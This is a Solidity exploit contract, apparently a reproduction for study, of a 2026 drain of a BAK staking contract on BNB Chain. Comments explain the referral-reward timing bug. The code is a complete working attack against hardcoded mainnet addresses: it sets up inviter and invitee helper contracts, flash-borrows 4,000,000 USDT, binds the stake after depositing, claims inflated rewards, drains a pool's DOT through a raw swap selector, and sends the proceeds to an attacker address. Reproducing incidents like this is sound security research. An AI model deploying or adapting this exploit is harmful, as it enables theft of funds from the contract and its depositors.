// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

// Playground reproduction of the 2026-12-07 BAK staking inviter-reward drain (BNB Chain).
// Same calls as the Foundry suite, with no cheats in the contract. The only pre-seed is the
// attacker's own 1,410 USDT (1,000 inviter stake + 2x5 invitee stakes + the 400 USDT flash fee),
// dealt to this contract by the recorder in setup exactly as the Foundry suite sources it with BNB.
//
// The BAK staking contract pays an inviter (>= 2 invitees) a referral reward worth 10% of what its
// invitees have staked, computed at claim time as the invitees' stake AS OF NOW multiplied by the
// WHOLE time since the inviter's last claim. Nothing is settled when an invitee deposits, binds, or
// withdraws, so a stake present for one block is credited for days.
//
// The attack is two transactions with a 6.1-day gap the recorder advances with a callScript warp:
//   prepare(): an Inviter contract stakes 1,000 USDT and two Invitee contracts stake 5 USDT each and
//              bind it, giving the inviter the two invitees the referral reward requires. (prepare runs
//              at the fork timestamp; the inviter's last-claim clock is set here.)
//   <warp 527,715 s>
//   run():     flash-borrow 4,000,000 USDT, deposit it into pool 0, bindInviter(inviter) AFTER the
//              deposit, and have the inviter claimRewards(0). The referral term multiplies the fresh
//              4,000,000 USDT by the full 6.1 days, paying ~24,156 BAK. The inviter exchanges 24,154.06
//              BAK for DOT through the contract's own fixed-price swap (selector 0x57710894, 6.74 BAK
//              per DOT), draining pool 6's entire DOT balance; the deposit is withdrawn and the loan
//              repaid in the same transaction.
// No price is moved and no oracle is read: the wrong value is a stake counted for time it was not staked.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IStaking {
    function deposit(uint256 amount, uint256 pid) external;
    function withdraw(uint256 amount, uint256 pid) external;
    function bindInviter(address inviter) external;
    function claimRewards(uint256 pid) external;
}

interface IPancakeV3Pool {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

// Plays the attacker's helper (0x1a02...): the inviter that staked days before the attack.
contract Inviter {
    function stake(IStaking staking, IERC20 usdt, uint256 amount) external {
        usdt.approve(address(staking), amount);
        staking.deposit(amount, 0);
    }

    function claimAndExchange(IStaking staking, IERC20 bak, IERC20 dot, uint256 pid, uint256 bakIn) external {
        staking.claimRewards(0);
        bak.approve(address(staking), bakIn);
        (bool ok,) = address(staking).call(abi.encodeWithSelector(0x57710894, pid, bakIn));
        require(ok, "BAK exchange failed");
        dot.transfer(msg.sender, dot.balanceOf(address(this)));
        bak.transfer(msg.sender, bak.balanceOf(address(this)));
    }
}

// One of the inviter's two small invitees.
contract Invitee {
    function stake(IStaking staking, IERC20 usdt, address inviter, uint256 amount) external {
        usdt.approve(address(staking), amount);
        staking.deposit(amount, 0);
        staking.bindInviter(inviter);
    }
}

contract Exploit {
    address constant ATTACKER = 0x1111111111111111111111111111111111111111;

    IERC20 constant USDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
    IERC20 constant BAK = IERC20(0x14E3416860F3502E5DCb437f309D0B0F9011C181);
    IERC20 constant DOT = IERC20(0x7083609fCE4d1d8Dc0C979AAb8c869Ea2C873402);
    IStaking constant STAKING = IStaking(0x8afEd9008897420CaCeB0aa6d2BdDCEfD9CdCaa3);
    IPancakeV3Pool constant FLASH_POOL = IPancakeV3Pool(0x92b7807bF19b7DDdf89b706143896d05228f3121); // USDT/USDC 0.01%

    uint256 constant USDT_POOL = 0;
    uint256 constant DOT_POOL = 6;
    uint256 constant OWN_STAKE = 1000 ether; // the inviter's stake, 6.1 days before the attack
    uint256 constant SMALL_STAKE = 5 ether; // each of the inviter's two invitees
    uint256 constant FLASH = 4_000_000 ether; // flash-borrowed in the attack transaction
    uint256 constant BAK_EXCHANGED = 24_154_060_619_827_726_288_606; // BAK the inviter exchanged for DOT

    Inviter public inviter;

    // Phase 1 (recorder calls this first, before advancing the clock): stand up the inviter with its
    // 1,000 USDT stake and two 5 USDT invitees. The inviter's last-claim clock is set here, at the fork
    // timestamp. With no price moved and nothing of substance staked, this earns a trickle of BAK.
    function prepare() external {
        inviter = new Inviter();
        USDT.transfer(address(inviter), OWN_STAKE);
        inviter.stake(STAKING, USDT, OWN_STAKE);
        for (uint256 i; i < 2; i++) {
            Invitee small = new Invitee();
            USDT.transfer(address(small), SMALL_STAKE);
            small.stake(STAKING, USDT, address(inviter), SMALL_STAKE);
        }
    }

    // Phase 2 entry (after the recorder warps 6.1 days): flash-borrow the invitee stake; everything
    // runs in the callback. Afterwards, forward the drained DOT to the attacker EOA.
    function run() external {
        FLASH_POOL.flash(address(this), FLASH, 0, "");
        DOT.transfer(ATTACKER, DOT.balanceOf(address(this)));
    }

    function pancakeV3FlashCallback(uint256 fee0, uint256, bytes calldata) external {
        require(msg.sender == address(FLASH_POOL), "not the pool");
        // Deposit the borrowed 4,000,000 USDT into pool 0, then bind it to the inviter AFTER the deposit
        // (deposit by an already-bound invitee would move the inviter's last-claim time; binding after
        // leaves the 6.1-day window intact).
        USDT.approve(address(STAKING), FLASH);
        STAKING.deposit(FLASH, USDT_POOL);
        STAKING.bindInviter(address(inviter));
        // THE BUG: claimRewards multiplies the invitees' 4,000,000 USDT stake, present for one block, by
        // the full 6.1 days since the inviter's last claim, paying ~24,156 BAK. The inviter exchanges
        // 24,154.06 of it for DOT at the contract's fixed 6.74 BAK/DOT price, draining pool 6's DOT.
        inviter.claimAndExchange(STAKING, BAK, DOT, DOT_POOL, BAK_EXCHANGED);
        // Withdraw the borrowed deposit and repay the flash loan (4,000,000 + 400 USDT fee) in full.
        STAKING.withdraw(FLASH, USDT_POOL);
        USDT.transfer(address(FLASH_POOL), FLASH + fee0);
    }
}
